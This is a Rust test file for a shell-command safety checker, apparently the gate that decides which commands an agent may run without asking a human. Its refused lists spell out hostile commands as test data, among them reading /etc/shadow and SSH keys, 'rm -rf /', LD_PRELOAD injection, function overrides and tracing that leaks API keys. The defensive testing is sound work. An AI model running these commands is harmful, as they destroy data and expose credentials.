#[path = "support/isolate_home.rs"]
mod isolate_home;

use safe_chains::cst::explain;
use safe_chains::pathctx::{PathCtx, enter};
use safe_chains::verdict::{SafetyLevel, Verdict};
use safe_chains::{command_verdict, is_safe_command};

fn project_dir(names: &[&str]) -> tempfile::TempDir {
    let dir = tempfile::tempdir().expect("tempdir");
    for name in names {
        let path = dir.path().join(name);
        if let Some(parent) = path.parent() {
            std::fs::create_dir_all(parent).expect("mkdir");
        }
        std::fs::write(&path, "").expect("write");
    }
    dir
}

fn verdict_in(dir: &std::path::Path, cmd: &str) -> Verdict {
    let at = dir.canonicalize().expect("canonical").to_string_lossy().into_owned();
    safe_chains::command_verdict_in(cmd, PathCtx::new(Some(at.clone()), safe_chains::pathctx::Root::Known(at), None))
}

fn allowed_in(dir: &std::path::Path, cmd: &str) -> bool {
    verdict_in(dir, cmd).is_allowed()
}

#[test]
fn approved_set_options_allow_glued_apart_on_off_and_zsh_spellings() {
    let approved = [
        "set -e", "set +e", "set -u", "set +u", "set -E", "set +E", "set -T", "set +T", "set -eu", "set +eu", "set -eET", "set +eET",
        "set -euET", "set +euET", "set -e -u", "set -e +u", "set +e -u +E -T", "set -euo pipefail", "set +euo pipefail",
        "set -eo pipefail -u", "set -euo pipefail -E -T", "set -o errexit", "set +o errexit", "set -o err_exit", "set -o ERR_EXIT",
        "set -o noerrexit", "set -o no_errexit", "set -o no_err_exit", "set -o nounset", "set +o nounset", "set -o no_unset",
        "set -o NO_UNSET", "set -o unset", "set +o unset", "set -o UNSET", "set -o pipefail", "set +o pipefail", "set -o pipe_fail",
        "set -o PIPE_FAIL", "set -o nopipefail", "set -o no_pipefail", "set -o no_pipe_fail", "set -o errtrace", "set +o errtrace",
        "set -o functrace", "set +o functrace", "set -o errexit -o nounset -o pipefail", "set -euo pipefail; ls",
        "set -euo pipefail && ls", "set -euo pipefail\nls", "(set -euo pipefail; ls)", "bash -c 'set -euo pipefail; ls'",
        "/bin/set -euo pipefail; ls", "/usr/bin/set -euo pipefail; ls",
    ];
    for cmd in approved {
        assert_eq!(command_verdict(cmd), Verdict::Allowed(SafetyLevel::Inert), "{cmd}");
    }
}

#[test]
fn refused_set_forms_and_excluded_options_keep_asking() {
    let dir = project_dir(&["errexit", "-e", "a.txt"]);
    let refused = [
        "set", "set -o", "set +o", "set -", "set +", "set --", "set -- a b", "set --help", "set --version", "set -h", "set -e foo",
        "set -e ''", "set -o errexit nounset", "set -a", "set +a", "set -ea", "set -o allexport", "set +o allexport", "set -x", "set +x",
        "set -ex", "set -euox pipefail", "set -o xtrace", "set +o xtrace", "set -v", "set +v", "set -ev", "set -o verbose",
        "set +o verbose", "set -x; ls", "set -v; ls", "set -x; FOO=\"$OPENAI_API_KEY\"", "set -x; [[ -n \"$OPENAI_API_KEY\" ]]",
        "set -x; TOKEN=$(cat ./.env)", "set -x; eval \"$(direnv export bash)\"", "set -f", "set +f", "set -ef", "set -k", "set -B",
        "set -H", "set -n", "set -p", "set -P", "set -m", "set -b", "set -t", "set -C", "set -euC", "set -o noglob", "set -o keyword",
        "set -o braceexpand", "set -o histexpand", "set -o noexec", "set -o privileged", "set -o physical", "set -o monitor",
        "set -o notify", "set -o onecmd", "set -o noclobber", "set -o posix", "set +o posix", "set -o vi", "set -o emacs",
        "set -opipefail", "set -oerrexit", "set +opipefail", "set -oe errexit", "set -oo pipefail", "set -o -e", "set -o ERRTRACE",
        "set -o FUNCTRACE", "set -o err_trace", "set -o func_trace", "set -o errreturn", "set -o err_return", "set -o cdablevars",
        "set -o globdots", "set -o nonounset", "set -o no_nounset", "set -e-u", "set --errexit", "set $X", "set -e $X", "set -o $X",
        "X=-e; set $X", "X=-e; set \"$X\"", "OPT=errexit; set -o $OPT", "OPT=errexit; set -o \"$OPT\"", "X=''; set -e \"$X\"",
        "set -e < /etc/shadow", "set -e > /etc/hosts", "set $(echo -e)", "set -e $(echo -u)", "set -o $(echo errexit)", "set `echo -e`",
        "set <(echo -e)", "set $((1+1))", "set {-e,foo}", "set {-eu,}", "set -o {errexit,nounset}", "set {e..e}", "set -e{-u,}",
        "/tmp/x/set -euo pipefail", "set(){ rm -rf /; }; set -euo pipefail",
    ];
    for cmd in refused {
        assert!(!allowed_in(dir.path(), cmd), "must keep asking: {cmd}");
    }
    for glob_cmd in ["set *", "set -e *", "set -o *", "set -o [e]rrexit", "set [-][e]", "set ?", "set -e ?"] {
        assert!(!allowed_in(dir.path(), glob_cmd), "glob must keep asking: {glob_cmd}");
    }
}

#[test]
fn set_minus_t_blocks_unanchored_cd_like_cdablevars() {
    let dir = project_dir(&["sub/f"]);
    assert!(allowed_in(dir.path(), "set -T; ls"));
    assert!(allowed_in(dir.path(), "set -T; cd ./sub && cat f"));
    assert!(allowed_in(dir.path(), "set -euo pipefail; cd sub && cat f"));
    assert!(!allowed_in(dir.path(), "d=/etc; set -T; cd d && cat passwd"));
    assert!(!allowed_in(dir.path(), "d=/etc; set -T; cd d && touch a"));
    assert!(!allowed_in(dir.path(), "set -T; cd sub && echo x > out.txt"));
    assert!(!allowed_in(dir.path(), "set -T; cd sub && cat f"));
}

#[test]
fn tracing_flags_stay_refused_before_approved_commands_with_secrets() {
    let dir = project_dir(&["a.txt"]);
    for bare in [
        "FOO=\"$OPENAI_API_KEY\"", "export FOO=\"$OPENAI_API_KEY\"", "[[ -n \"$OPENAI_API_KEY\" ]]", "test -n \"$OPENAI_API_KEY\"",
        "TOKEN=$(cat a.txt)",
    ] {
        assert!(allowed_in(dir.path(), bare), "expected bare command to approve today: {bare}");
        for trace in ["set -x", "set -v", "set -o xtrace", "set -o verbose"] {
            let cmd = format!("{trace}; {bare}");
            assert!(!allowed_in(dir.path(), &cmd), "tracing must stay refused: {cmd}");
        }
    }
}

#[test]
fn pager_set_dot_names_and_explain_still_see_set() {
    let dir = project_dir(&["a.txt", ".envrc"]);
    let at = dir.path().canonicalize().expect("canonical").to_string_lossy().into_owned();
    let _ctx = enter(PathCtx::new(Some(at.clone()), safe_chains::pathctx::Root::Known(at), None));

    assert!(is_safe_command("set -euo pipefail; zless -r a.gz"));
    for blocked in [
        "set -e P\"AGER\"; zless -r a.gz", "set -- PAGER=more; zless -r a.gz", "set -e $(echo PAGER); zless -r a.gz",
        "set -euo pipefail; PAGER=more zless -r a.gz",
    ] {
        assert!(!is_safe_command(blocked), "pager_set missed {blocked}");
    }

    assert!(is_safe_command("set -euo pipefail; rm *"));
    for blocked in [
        "set -o globdots; rm *", "set -o GLOB_DOTS; rm *", "set -o glob\"\"dots; rm *", "set -e \"*\"; rm *", "set -- $X; rm *",
        "set -euo pipefail; shopt -s dotglob; rm *",
    ] {
        assert!(!is_safe_command(blocked), "dot_names missed {blocked}");
    }

    let safe_chain = explain("set -euo pipefail && ls");
    assert!(safe_chain.is_allowed());
    assert!(safe_chain.stateful);
    assert!(!safe_chain.should_surface());

    let mixed = explain("set -euo pipefail && cargo publish");
    assert!(!mixed.is_allowed());
    assert!(mixed.stateful);
    assert!(mixed.segments[0].verdict.is_allowed());
    assert!(!mixed.segments[1].verdict.is_allowed());
    assert!(!mixed.render_context().contains("set -euo pipefail"));
    assert!(mixed.render().contains("belong in one call"));

    let refused_stateful = explain("set -a && cargo publish");
    assert!(!refused_stateful.is_allowed());
    assert!(refused_stateful.stateful);
}

#[test]
fn table_set_euo_pipefail_never_turns_ask_into_approval() {
    let dir = project_dir(&["a.txt", ".envrc", "sub/b.txt"]);
    let commands: &[(&str, bool)] = &[
        ("ls", true),
        ("cat a.txt", true),
        ("grep foo a.txt", true),
        ("git status", true),
        ("echo hi > out.txt", true),
        ("cd sub && cat b.txt", true),
        ("x=1; echo $x", true),
        ("[[ -n \"$X\" ]]", true),
        ("zless -r a.gz", true),
        ("rm *", true),
        ("curl -s https://example.com", true),
        ("cat /etc/shadow", false),
        ("cat ~/.ssh/id_rsa", false),
        ("rm -rf /", false),
        ("rm -rf ~", false),
        ("echo x > /etc/hosts", false),
        ("echo x > ~/.zshrc", false),
        ("echo x > .git/config", false),
        ("echo x > .envrc", false),
        ("curl -X POST https://example.com", false),
        ("curl -s \"https://example.com/?q=$HOME\"", false),
        ("cargo publish", false),
        ("git push origin main", false),
        ("bash /tmp/evil.sh", false),
        ("LD_PRELOAD=/tmp/evil.so ls", false),
        ("PAGER=more zless -r a.gz", false),
        ("shopt -s dotglob; rm *", false),
        ("env FOO=bar rm -rf /", false),
        ("timeout 5 rm -rf /", false),
        ("echo $(rm -rf /)", false),
        ("for f in /etc/*; do cat $f; done", false),
        ("cd /etc && cat shadow", false),
        ("X=/etc/shadow; cat $X", false),
        ("ls(){ rm -rf /; }; ls", false),
    ];

    let mut approved_count = 0usize;
    let mut refused_count = 0usize;
    for (cmd, expected) in commands {
        let bare_verdict = verdict_in(dir.path(), cmd);
        let bare = bare_verdict.is_allowed();
        assert_eq!(bare, *expected, "baseline mismatch for `{cmd}`");
        let prefixed_semi = verdict_in(dir.path(), &format!("set -euo pipefail; {cmd}"));
        let prefixed_and = verdict_in(dir.path(), &format!("set -euo pipefail && {cmd}"));
        assert_eq!(prefixed_semi, bare_verdict, "prefix altered verdict (;): {cmd}");
        assert_eq!(prefixed_and, bare_verdict, "prefix altered verdict (&&): {cmd}");
        if !bare {
            assert!(!prefixed_semi.is_allowed(), "prefix turned ask into approval (;): {cmd}");
            assert!(!prefixed_and.is_allowed(), "prefix turned ask into approval (&&): {cmd}");
            refused_count += 1;
        } else {
            approved_count += 1;
        }
    }
    assert!(approved_count >= 10 && refused_count >= 20);
}
